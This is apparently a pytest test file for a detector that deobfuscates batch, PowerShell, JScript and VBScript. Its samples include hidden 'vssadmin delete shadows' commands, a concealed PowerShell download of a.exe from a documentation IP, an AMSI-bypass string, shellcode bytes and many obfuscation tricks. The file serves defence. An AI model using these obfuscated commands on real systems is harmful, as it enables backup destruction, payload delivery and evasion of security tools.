"""CR-47: a script is read as Windows would read it, so that a command split into pieces, kept in
variables or packed as data is seen like one that is written out.

Nothing here is run. The commands point at documentation addresses (RFC 5737) and .invalid
names, and the "programs" are headers followed by filler."""

import base64
import gzip
import random
import time
import warnings
import zlib

import pytest

from detectors import constant_values as V
from detectors.cmd_reader import read_batch, read_command
from detectors.constant_folding import fold
from detectors.scoring import ScoringMatrix
from detectors.script_analysis import MAX_DECODED, MAX_TOTAL_DECODED, ScriptAnalyzer, ScriptResult, _t_base64
from detectors.script_data import carried
from detectors.script_markers import HIDDEN
from detectors.script_spelling import READ_AS, drives_windows, spelled
from tests.test_scanner_integration import scanner  # noqa: F401  (fixture)

FETCH = "powershell -w hidden iwr http://203.0.113.9/a.exe -OutFile a.exe"


def analyse(text, language):
    raw = text if isinstance(text, bytes) else text.encode()
    return ScriptAnalyzer().analyze_bytes(raw, ScriptResult(is_script=True, language=language))


def points(result):
    return ScoringMatrix().score({"script": {
        "language": result.language, "categories": result.categories, "encoded": result.encoded,
        "obfuscation": result.obfuscation}}).risk_score


# ------------------------------------------------------------------------ batch files
@pytest.mark.parametrize("text, says", [
    ("set a=vss&set b=admin\n%a%%b% delete shadows /all", "vssadmin delete shadows /all"),
    ("set k=abcdefghijklmnopqrstuvwxyz\n%k:~21,1%%k:~18,1%%k:~18,1%admin delete shadows", "vssadmin delete shadows"),
    ("v^ss^admin de^lete sha^dows /a^ll", "vssadmin delete shadows /all"),
    ("p%qq%ow%ww%ers%ee%hell -c x", "powershell -c x"),                       # names with no value
    ('set "w=set "\n%w%"m=vss"\n%w%"n=admin"\n%m%%n% delete shadows', "vssadmin delete shadows"),
    ("setlocal enabledelayedexpansion\nset x=vss\nset y=admin\n!x!!y! delete shadows", "vssadmin delete shadows"),
    ("setlocal enabledelayedexpansion\nset n=2\nset a2=vssadmin\n!a%n%! delete shadows", "vssadmin delete shadows"),
    ("set s=vssQQadmin dQQelete shaQQdows\n%s:QQ=%", "vssadmin delete shadows"),
    ("set x=vssadmin delete shadows\ncall %%x%%", "call vssadmin delete shadows"),
    ("goto a3\n:a2\n%x%%y% delete shadows\ngoto end\n:a1\nset y=admin\ngoto a2\n:a3\nset x=vss\ngoto a1\n:end",
     "vssadmin delete shadows"),
    ("for %%s in (sql vss backup) do net stop %%s /y", "net stop sql /y & net stop vss /y & net stop backup /y"),
    ("for %%s in (sql vss) do (\n sc config %%s start= disabled\n net stop %%s\n)", "net stop vss"),
    ("for %%s in (a b) do (\n for %%t in (1 2) do (\n  echo %%s%%t\n )\n)", "echo b2"),
    ("setlocal enabledelayedexpansion\nset r=nimdassv\nfor /l %%i in (7,-1,0) do set f=!f!!r:~%%i,1!\n!f! delete",
     "vssadmin delete"),
    ("cmd /c exit 118\nset v=%=exitcodeAscii%\n%v%ssadmin delete shadows", "vssadmin delete shadows"),
    ("vssad^\nmin delete ^\nshadows", "vssadmin delete shadows"),
    ("%comspec% /c %comspec:~-7,3%", "cmd"),
    ('if exist "C:\\x y" (set a=vss) else (set a=vss)\n%a%admin delete shadows', "vssadmin delete shadows"),
    ('set "\u00e9\u00e8=vssadmin"\n%\u00e9\u00e8% delete shadows', "vssadmin delete shadows"),
    ("set x=vssadmin && set y=delete \n%x%%y%shadows", "vssadmin delete shadows"),
    ("curl -o %TEMP%\\a.exe http://x.invalid/a.exe", "%TEMP%\\a.exe"),                  # stays a name
    ('powershell -c "gc \'%~f0\'"', "%~f0"),
])
def test_a_batch_file_is_read_as_cmd_reads_it(text, says):
    assert says in read_batch(text)[0]


@pytest.mark.parametrize("line", [
    'cmd /V:ON /C "set u=admvsin&&FOR %A IN (3 4 4 0 1 2 5 6 1337) DO set f=!f!!u:~%A,1!&&IF %A==1337 CALL %f:~-8% x"',
    'cmd /v:on /c "set x=x nimdassv&&for /L %A IN (9,-1,0) DO set r=!r!!x:~%A,1!&&if %A==0 call %r%"',
    'cmd /V/C "set s=vssaZmin x&&call %s:Z=d%"',
    'cmd /c "set x=vss&&set y=admin&&cmd /c %x%%y% x"',
])
def test_a_command_line_for_cmd_is_read_too(line):
    assert "vssadmin x" in read_command(line)[0].replace("vssadmin  ", "vssadmin ")


# ----------------------------------------------------- PowerShell, JScript and VBScript
@pytest.mark.parametrize("text, says", [
    ("&(\"{1}{0}\" -f 'ex','i') ((&(\"{0}{1}{2}\" -f 'New','-Ob','ject') Net.WebClient).\"Down`load`String\"('x'))",
     "iex ((& New-Object Net.WebClient).DownloadString('x'))"),
    ("$a='ht'; $b=\"${a}tp\"; $c=$b+'://x.invalid/a'; iwr $c", "iwr 'http://x.invalid/a'"),
    ("$b = \"$('ht'+'tp')://x.invalid\"; iwr $b", "iwr 'http://x.invalid'"),
    ("-join [char[]](105,101,120)", "'iex'"),
    ("([char[]](105,101,120)) -join ''", "'iex'"),
    ("[string]::join('', ('i','e','x'))", "'iex'"),
    ("[char](32+73)+[char]0x65+[char]([int]'120')", "'iex'"),
    ("(108,96,125 | ForEach-Object { [char]($_ -bxor 5) }) -join ''", "'iex'"),
    ("-join ('69 65 78'.split(' ') | % { [char]([convert]::toint32($_,16)) })", "'iex'"),
    ("foreach($c in (106,102,121)){ $r += [char]($c - 1) }; & $r 'x'", "iex 'x'"),
    ("$s='xei'; $s[-1..-($s.Length)] -join ''", "'iex'"),
    ("$x = 'x','e','i'; [array]::Reverse($x); -join $x", "'iex'"),
    ("([regex]::Matches('xei','.','RightToLeft') | % {$_.value}) -join ''", "'iex'"),
    ("&($pshome[21]+$pshome[30]+'x') 'a'", "iex 'a'"),
    ("&($env:comspec[4,15,25]-join'') 'a'", "iex 'a'"),
    ("('hXXp://x.invalid'.Replace('XX','tt'))", "'http://x.invalid'"),
    ("'hQQtQQtQQp' -replace 'QQ',''", "'http'"),
    ("('i#e#x' -split '#') -join ''", "'iex'"),
    ("$w = New-Object -ComObject WScript.Shell; $w.Run('a')", "CreateObject('WScript.Shell').Run('a')"),
    ("[Ref].Assembly.GetType('A.Ams'+'iUtils').GetField('ams'+'iInitFailed','NonPublic,Static')",
     "GetField('amsiInitFailed', 'NonPublic,Static')"),
    ("$x = @'\nvssadmin\n'@\n& $x delete shadows", "& vssadmin delete shadows"),
    ("$t = [Text.Encoding]::UTF8.GetString((105,101,120)); & $t 'a'", "iex 'a'"),
    ("In`v`oke-Exp`ression 'b'", "Invoke-Expression 'b'"),
    ("function f { iwr $u }\n$u = 'http://x.invalid/q'\nf", "iwr 'http://x.invalid/q'"),
    ("$k = 'a' + $unknown + 'b'", "'a' + $unknown + 'b'"),
    ("Get-ChildItem $dir | Where-Object { $_.Length -gt 5 }", "Get-ChildItem $dir | Where-Object { $_.Length -gt 5 }"),
])
def test_powershell_texts_are_put_together(text, says):
    assert says.lower() in fold(text, "powershell").text.lower()


@pytest.mark.parametrize("pattern, kept", [
    ("[[t]", "vsa&|~-"), ("[a&&]", "vst[|~-"), ("[a||]", "vst[&~-"), ("[a~~]", "vst[&|-"), ("[+--]", "vsta[&|~"), ("[z-a]", None),
])
def test_a_set_of_characters_is_read_without_a_warning(pattern, kept):
    """Python warns that it may read `[[a]` as a set of sets one day; it went to the user's screen."""
    with warnings.catch_warnings():
        warnings.simplefilter("error")
        text = fold(f"'vsta[&|~-' -replace '{pattern}',''", "powershell").text
    assert text == (f"'{kept}'" if kept else f"'vsta[&|~-' -replace '{pattern}', ''")


@pytest.mark.parametrize("text, says", [
    ('var s = new ActiveXObject("WScr"+"ipt.Sh"+"ell"); s["R"+"un"]("a", 0);', "CreateObject('WScript.Shell').Run('a'"),
    ("var a='WSjunkcript.Shjunkell'.split('junk').join(''); var b = WScript.CreateObject(a); b.Run('x')",
     "CreateObject('WScript.Shell').Run('x')"),
    ("var x = 'llehS.tpircSW'.split('').reverse().join('');", "'WScript.Shell'"),
    ("String.fromCharCode(87^0, 80+3, 0x63)", "'WSc'"),
    ("var q = '\\x57\\x53\\x63" + "\\" + "u0072ipt';", "'WScript'"),
    ("var r = 'WQSQcript'.replace(/Q/g, '');", "'WScript'"),
    ("var arr=['WScript','.She','ll']; new ActiveXObject(arr[0]+arr[1]+arr[2])", "ActiveXObject('WScript.Shell')"),
    ("/* a */ var v = 'WS' /* b */ + /* c */ 'cript'; // tail", "'WScript'"),
    ("x = y / 2; var s = 'a' + 'b'; z = q.replace(/['\"]/g, ''); var t = 'c' + 'd';", "t = 'cd'"),
    ("var m = 'ru'; m += 'n'; o[m]('cmd')", "o.run('cmd')"),
    ("var u = unescape('%57%53cript');", "'WScript'"),
    ("function g(){return new ActiveXObject(p)} var p='Shell.'+'Application'; g()", "ActiveXObject('Shell.Application')"),
    ("var n = a & 'x'; var m = 7 % 0; var k = 5 / 0;", "7 % 0"),                       # no value: stays
])
def test_jscript_texts_are_put_together(text, says):
    assert says.lower() in fold(text, "jscript").text.lower()


@pytest.mark.parametrize("text, says", [
    ('Set s = CreateObject("WScr" & "ipt." & "Shell")\ns.Run "x"', "CreateObject('WScript.Shell').Run \"x\""),
    ("Execute(Chr(87) & Chr(&H53) & ChrW(99))", '"WSc"'),
    ('x = "WS"\nx = x & "cript"\nx = x & ".Shell"\nSet y = CreateObject(x)', 'CreateObject("WScript.Shell")'),
    ('a = Replace("WQQScQQript","QQ","")\nb = StrReverse("llehS")\nCreateObject(a & "." & b)',
     'CreateObject("WScript.Shell")'),
    ("Chr(174/2) & Chr(100-17)", '"WS"'),
    ('p = Split("a|b|c","|")\nq = p(0) & p(2)\nMsgBox q', 'MsgBox "ac"'),
    ('z = Join(Array("W","S","c"),"")\nExecute z', 'Execute "WSc"'),
    ('If x = "abc" Then y = "d" & "e"\nMsgBox x', "MsgBox x"),                        # a question, not a value
    ('a = "one" & _\n "two"', '"onetwo"'),
])
def test_vbscript_texts_are_put_together(text, says):
    assert says.lower() in fold(text, "vbscript").text.lower()


# ------------------------------------------------------------------- data in a script
def _deflate(raw):
    packer = zlib.compressobj(9, zlib.DEFLATED, -15)
    return packer.compress(raw) + packer.flush()


def _b64(raw):
    return base64.b64encode(raw).decode()


def _lines(text, width=64):
    return "\n".join(text[at:at + width] for at in range(0, len(text), width))


RAW = FETCH.encode()
PROGRAM = b"MZ" + b"\x90\0" * 29 + (64).to_bytes(4, "little") + b"PE\0\0" + bytes(range(256)) * 4


@pytest.mark.parametrize("text", [
    f"x('{_b64(gzip.compress(RAW))}')",
    f"x('{_b64(_deflate(RAW * 2))}')",
    f"x('{_b64(zlib.compress(RAW * 2))}')",
    "x = @'\n" + _lines(_b64(RAW * 3)) + "\n'@",
    f"x('{_b64(RAW + b'  ')[::-1]}')",
    "\n".join(f"echo {line}>>%TEMP%\\a.txt" for line in _lines(_b64(RAW), 40).split("\n")),
    f'x = "{RAW.hex()}"',
    f'x = "{RAW.hex("-")}"',
    "x = (" + ", ".join(hex(byte) for byte in RAW) + ")",
    'x = "' + "!".join(str(byte) for byte in RAW) + '"',
    'x = "' + ",".join(str(byte + 7) for byte in RAW) + '"',                          # one number added
    'x = "' + ",".join(str(byte + 1000) for byte in RAW) + '"',
    "x = (" + ",".join(str(byte ^ 35) for byte in RAW) + ")",                         # or XORed
    f"x('{_b64(bytes(byte ^ 0x5A for byte in RAW * 2))}')",
    f"x('{_b64(bytes(byte ^ 0x5A for byte in FETCH.encode('utf-16-le')))}')",
    "x = Array(" + ", _\n".join(",".join(map(str, RAW[at:at + 8])) for at in range(0, len(RAW), 8)) + ")",
    'x = "' + FETCH[::-1] + '"',
], ids=["gzip", "deflate", "zlib", "lines", "backwards base64", "echo", "hex", "hex-", "0x", "!", "+7", "+1000",
        "xor", "xor base64", "xor wide", "vb lines", "backwards"])
def test_text_packed_as_data_is_found(text):
    assert any("http://203.0.113.9/a.exe" in found for found in carried(text).texts)


@pytest.mark.parametrize("step", range(2, 10))
def test_text_hidden_among_other_characters_is_found(step):
    rng = random.Random(step)
    for start in (0, step - 1):
        def spread(text, start=start):
            return "".join("".join(rng.choice("abcdefgh klm") for _ in range(start)) + char
                           + "".join(rng.choice("nopqrst uvw") for _ in range(step - start - 1)) for char in text)
        found = carried("", [spread(FETCH), spread("$c.DownloadFile($u,$p)")]).texts
        assert any(FETCH in text and "DownloadFile" in text for text in found)


@pytest.mark.parametrize("text", [
    f"x('{_b64(PROGRAM)}')",
    "-----BEGIN CERTIFICATE-----\n" + _lines(_b64(PROGRAM)) + "\n-----END CERTIFICATE-----",
    f"x('{_b64(gzip.compress(PROGRAM))}')",
    f"x='{PROGRAM.hex()}'",
    "x=(" + ",".join(map(str, PROGRAM)) + ")",
    "x=" + ",".join(f"0x{byte:02X}" for byte in PROGRAM),
    f"x('{_b64(bytes(byte ^ 0x5A for byte in PROGRAM))}')",
])
def test_a_program_packed_as_data_is_found(text):
    assert carried(text).programs == ["Windows program"]


@pytest.mark.parametrize("text", [
    "md5 = 'd41d8cd98f00b204e9800998ecf8427e'; sha = '" + "ab" * 32 + "'",
    "points = [0.5, 0.25, 12, 13, 14, 15, 16, 200, 220, 230, 5, 7, 9, 11, 45]",
    f"x('{_b64(random.Random(4).randbytes(4000))}')",
    "guid = 'C08AFD90-F2A1-11D1-8455-00A0C91F3880'",
    "MZ is how a program starts; 4D5A in hexadecimal",
])
def test_ordinary_data_gives_nothing(text):
    found = carried(text, [text])
    assert found == ([], [], [], False)


# --------------------------------------------------------------- what the analyser says
PIECES = [
    ("batch", "v^ss^admin de^lete sha^dows /a^ll /qu^iet", {"recovery"}),
    ("batch", 'v"ssadm"in delete shadows', {"recovery"}),
    ("batch", 'set a=pow\nset b=ersh\n%a%%b%ell -c "Start-Pr`ocess x"', {"execute"}),
    ("PowerShell", "&(\"{1}{0}\" -f 'ex','i') $code", {"execute"}),
    ("PowerShell", "[Ref].Assembly.GetType('System.Management.Automation.Ams'+'iUtils')", {"defence_evasion"}),
    ("PowerShell", "sal zz iex\nzz ('vssad'+'min delete shadows')", {"execute", "recovery"}),
    ("PowerShell", "(gv '*mdr*').Name[3,11,2] -join '' | % { & $_ 'a' }", {"execute"}),
    ("PowerShell", "$c = 'cmd /c v^ssadmin del^ete shadows'; & cmd /c $c", {"recovery"}),
    ("JScript", 'var s=new ActiveXObject("WScr"+"ipt.Sh"+"ell");s["R"+"un"]("vssad"+"min delete shadows")', {"execute", "recovery"}),
    ("VBScript", 'Execute Replace("CreateObjeQQct(""WScrQQipt.Shell"").RuQQn ""x""","QQ","")', {"execute"}),
    ("VBScript", 'GetObject("new:{72C24DD5-D70A-438B-8A42-98424B88AFB8}").Run "a"', {"execute"}),
    ("HTML Application", '<script language="VBScript">s = "WScript.S" & "hell"\nCreateObject(s).Run "a"</script>', {"execute"}),
    ("JScript", "var c = 'swodahs eteled nimdassv'; new ActiveXObject('WScript.Shell').Run(c.split('').reverse().join(''));",
     {"execute", "recovery"}),
    ("batch", "powershell -c \"$a='" + ",".join(str(ord(char) ^ 7) for char in "vssadmin delete shadows /all")
     + "'.split(',')|%{[char]($_ -bxor 7)}\"", {"recovery"}),
]


@pytest.mark.parametrize("language, text, categories", PIECES)
def test_a_command_in_pieces_counts_and_is_called_hidden(language, text, categories):
    result = analyse(text, language)
    assert set(result.categories) == categories
    assert HIDDEN in result.obfuscation and not result.cut


@pytest.mark.parametrize("language, text, categories", [
    # base64 and variables have ordinary uses: what they hold counts, that they hold it does not
    ("batch", "powershell -enc " + _b64("vssadmin delete shadows".encode("utf-16-le")), {"recovery", "execute"}),
    ("batch", "set e=" + _b64("vssadmin delete shadows".encode("utf-16-le")) + "\npowershell -enc %e%", {"recovery", "execute"}),
    ("batch", "set TOOL=%SystemRoot%\\System32\\vssadmin.exe\n%TOOL% delete shadows /all", {"recovery"}),
    ("VBScript", 'KEY = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\"\nsh.RegWrite KEY & "Run\\App", "a.exe"', {"persistence"}),
    ("PowerShell", "$verb = 'Start'; & ($verb + '-Process') notepad", {"execute"}),
])
def test_a_command_kept_in_a_variable_is_not_called_hidden(language, text, categories):
    result = analyse(text, language)
    assert set(result.categories) == categories
    assert HIDDEN not in result.obfuscation


def test_hiding_a_command_adds_to_its_points():
    plain, hidden = (analyse(text, "batch") for text in ("vssadmin delete shadows", "v^ssadmin delete shadows"))
    assert (points(plain), points(hidden)) == (70, 90)


SHELLCODE_BYTES = bytes.fromhex("fc4883e4f0e8c0000000") + bytes(range(1, 90))


@pytest.mark.parametrize("language, text, categories, expected", [
    ("PowerShell", f"$b = [Convert]::FromBase64String('{_b64(PROGRAM)}')", {"carries_program"}, 45),
    ("PowerShell", f"[IO.File]::WriteAllBytes($p, [Convert]::FromBase64String('{_b64(PROGRAM)}')); Start-Process $p",
     {"carries_program", "unpack", "execute"}, 65),
    ("PowerShell", "[Byte[]] $b = " + ",".join(f"0x{byte:02x}" for byte in SHELLCODE_BYTES), {"shellcode"}, 65),
    ("PowerShell", "[Byte[]] $b = " + ",".join(str(byte ^ 35) for byte in SHELLCODE_BYTES), {"shellcode"}, 65),
])
def test_a_program_in_the_data_of_a_script_counts(language, text, categories, expected):
    result = analyse(text, language)
    assert set(result.categories) == categories and points(result) == expected


def test_a_fault_in_a_reader_keeps_what_the_script_says_as_written(monkeypatch):
    def fault(*_args):
        raise IndexError("made for this test")
    monkeypatch.setattr("detectors.script_analysis.spelled", fault)
    result = analyse("vssadmin delete shadows", "batch")
    assert set(result.categories) == {"recovery"} and result.cut


@pytest.mark.parametrize("switch", ["-e", "-ec", "-En", "-enco", "-EncodedComman", "/enc", chr(0x2013) + "enc",
                                    chr(0x2015) + "EncodedCommand", "-nop -w hidden -enc"])
@pytest.mark.parametrize("quote", ["", '"'])
def test_every_spelling_of_the_encoded_command_is_decoded(switch, quote):
    data = _b64("vssadmin delete shadows /all".encode("utf-16-le"))
    result = analyse(f"powershell {switch} {quote}{data}{quote}", "batch")
    assert set(result.categories) == {"recovery", "execute"} and result.decoded_layers == 1


@pytest.mark.parametrize("text", ["powershell -Encoding UTF8 -File a.ps1", "powershell -File b.ps1 -e production"])
def test_other_switches_are_not_an_encoded_command(text):
    assert not analyse(text, "batch").categories


@pytest.mark.parametrize("raw", [
    b"\xff\xfe\r\nvssadmin delete shadows /all",                     # a mark for two bytes, on single bytes
    b"\xff\xfe" + "vssadmin delete shadows".encode("utf-16-le"),     # and where it is true
    b"v\0ssadmin del\0ete shadows",
    "vssadmin delete shadows".encode("utf-16-le"),
    b"set \xe9\xe8=vss\r\nset \xe9\xe9=admin\r\n%\xe9\xe8%%\xe9\xe9% delete shadows",     # not UTF-8
])
def test_the_bytes_of_a_script_do_not_hide_it(raw):
    assert "recovery" in analyse(raw, "batch").categories


# --------------------------------------------------------------------- ordinary scripts
@pytest.mark.parametrize("language, text", [
    ("batch", "@echo off\nsetlocal\nset CC=cl\nset OUT=build\n%CC% /nologo /Fo%OUT%\\ main.c || exit /b 1\n"
              "for %%f in (a b c) do copy /y %%f.txt \"%OUT%\\%%f.txt\"\n"),
    ("PowerShell", "param([string]$Path = 'C:\\Data')\n$files = Get-ChildItem -Path $Path -Filter *.log\n"
                   "$total = ($files | Measure-Object Length -Sum).Sum\n\"Total: $([math]::Round($total / 1MB, 2)) MB\"\n"),
    ("JScript", "function add(a, b) { return a + b; }\nvar list = ['x', 'y'].map(function (v) { return v + 1; });\n"
                "document.getElementById('total').innerHTML = '<b>' + add(1, 2) + '</b>';\n"),
    ("VBScript", 'Set fso = CreateObject("Scripting.FileSystemObject")\nFor Each f In fso.GetFolder("C:\\Logs").Files\n'
                 '  If f.Size > 1024 Then WScript.Echo f.Name & " " & f.Size\nNext\n'),
])
def test_ordinary_scripts_stay_without_a_finding(language, text):
    result = analyse(text, language)
    assert (result.categories, result.obfuscation, result.cut) == ({}, [], False)


def test_a_web_page_script_is_not_taken_for_one_that_drives_windows():
    assert not drives_windows("class A { constructor() { this[0] = eval; } }; new Function('return this')()")
    for text in ("new ActiveXObject(x)", "this['Act' + y](z)", "[]['constructor']('a')", "var _0x3f2a = 1", "eval (x)"):
        assert drives_windows(text), text


def test_a_script_that_says_what_it_does_has_no_second_reading():
    assert spelled("echo hello\r\ncopy a.txt b.txt", READ_AS["batch"]) == ("", [], False)


# --------------------------------------------------------------- limits and hostile text
def test_a_text_encoded_too_deeply_is_not_called_complete(scanner, tmp_path):
    text = "hello world message"
    for _ in range(9):
        text = f"atob('{_b64(text.encode())}')"
    (tmp_path / "deep.js").write_text(text, encoding="ascii")
    (tmp_path / "flat.js").write_text(f"atob('{_b64(b'hello world message')}')", encoding="ascii")
    deep, flat = (scanner.scan_file(str(tmp_path / name)) for name in ("deep.js", "flat.js"))
    assert "encoded too deeply" in deep["scan_results"]["script_analysis"]["not_checked"]
    assert (deep["scan_status"], flat["scan_status"]) == ("partial", "complete")


SIZE = 400_000


@pytest.mark.parametrize("language, unit", [
    ("PowerShell", "$x='aaaaaaaa';$y=$x+$x;"), ("PowerShell", "$x+='abcdefgh';"), ("PowerShell", "(1..99999);"),
    ("PowerShell", "((1..900)|%{[char]($_ -bxor 5)})-join'';"), ("PowerShell", "1,"), ("PowerShell", "("),
    ("PowerShell", '"$('), ("PowerShell", "105,101,120,"), ("PowerShell", "'llehsrewop'\n"),
    ("JScript", "/['ActiveX"), ("JScript", "'a'+"), ("JScript", "x[0]=['a','b'].join('');"), ("JScript", "\\x41"),
    ("VBScript", 'x=x&"abc"\n'), ("VBScript", "Chr(65)&"), ("VBScript", '"'),
    ("batch", "%a%%a%\n"), ("batch", "%"), ("batch", "^"), ("batch", "for /l %%i in (1,1,1000) do echo %%i\n"),
    ("batch", "for %%i in (1 2 3) do (\n"), ("batch", "cmd /c "), ("HTML Application", 'x=x&"ab"+"cd";\n'),
])
def test_hostile_texts_are_read_in_bounded_time(language, unit):
    start = time.perf_counter()
    analyse(unit * (SIZE // len(unit)), language)
    assert time.perf_counter() - start < 20              # about a second here, slower on a shared runner


def test_random_texts_never_stop_a_reader():
    common = ["'a'", '"b"', "'abc'", "(", ")", "[", "]", "{", "}", ",", ".", "+", "-", "=", "+=", "&", "|", "*", "/",
              "%", ";", "\n", " ", "x", "0", "1", "-1", "65", "0x41", "70000", "''", "::", "!", "\\", "\0",
              chr(0x212A), "/a/g", "$x", "${x}", "$(", "@(", "..", "$_", "foreach", "in", "[char]", "[char[]]",
              "@'\nab\n'@", "<#", "#", "/*", "//", "\\x41", "Set x =", "If ", " Then ", "_\n", "Rem ", "&H41"]
    batch = ["%", "!", "^", '"', "(", ")", "&", "|", "set ", "set /a ", "x=", "y=%x%", "%x%", "!x!", "%x:~1,2%",
             "%x:a=b%", "for %%i in (a b) do ", "for /l %%i in (1,1,3) do ", "if a==a ", "else ", "call ", "cmd /c ",
             "cmd /v:on /c ", "exit 65", "\n", " ", "rem ", "::", "a", "0", "=", "%=exitcodeAscii%", "\0", "~", ":"]
    words = {language: common + [name + "(" for name in V.FUNCTIONS[language]] + list(V.OPERATORS[language])
             + ["." + name + "(" for name in V.METHODS] + [f"[{kind}]" for kind in V.CASTS]
             for language in ("powershell", "jscript", "vbscript")}
    rng = random.Random(47)
    for _ in range(1500):
        for language, vocabulary in words.items():
            fold("".join(rng.choice(vocabulary) for _ in range(rng.randint(1, 50))), language)
        text = "".join(rng.choice(batch) for _ in range(rng.randint(1, 50)))
        read_batch(text)
        read_command(text)
        analyse(text + "".join(rng.choice(common) for _ in range(20)), rng.choice(list(READ_AS)))


def _bomb(number, times):
    return base64.b64encode(gzip.compress(f"-join('a{number}','b'); ".encode() * times, 9)).decode()


def _packed(command):
    return f"Start-Packed '{base64.b64encode(gzip.compress(command)).decode()}'"


PACKED = _packed(b"vssadmin delete shadows /all /quiet")
IN_PIECES = _packed(b"& ('{1}{0}' -f 'min delete shadows /all', 'vssad')")


def test_packed_texts_are_not_all_unpacked_at_once():
    """40 of them took 40 MB, and a script of 5 MB more than 3 GB: the worker was stopped for it."""
    texts = _t_base64("".join(f"Use-Data '{_bomb(number, 55_000)}'\n" for number in range(40)))
    assert MAX_TOTAL_DECODED < sum(map(len, texts)) < MAX_TOTAL_DECODED + MAX_DECODED


def test_a_decoded_text_is_read_in_the_language_around_it():
    """Nothing in it says that it is PowerShell."""
    assert "recovery" in analyse(IN_PIECES, "PowerShell").categories


@pytest.mark.parametrize("small", [PACKED, IN_PIECES], ids=["plain", "in pieces"])
@pytest.mark.parametrize("before", [9, 40])
def test_large_texts_do_not_hide_a_small_one(monkeypatch, before, small):
    monkeypatch.setattr("detectors.script_analysis.MAX_TOTAL_DECODED", 800_000)
    monkeypatch.setattr("detectors.script_data.MAX_ROOM", 1_600_000)
    bombs = "".join(f"Use-Data '{_bomb(number, 7000)}'\n" for number in range(before))
    result = analyse(bombs + small, "PowerShell")
    assert "recovery" in result.categories and result.cut


@pytest.mark.parametrize("pack", [gzip.compress, bytes])
@pytest.mark.parametrize("line", ["# a comment\n", "# \u20ac\n"])        # and one that is cut within a character
def test_a_text_that_is_longer_than_what_is_read_is_called_cut(pack, line):
    data = base64.b64encode(pack((line * 200_000 + "vssadmin delete shadows /all").encode())).decode()
    assert analyse(f"iex '{data}'", "PowerShell").cut
    assert not analyse(PACKED, "PowerShell").cut
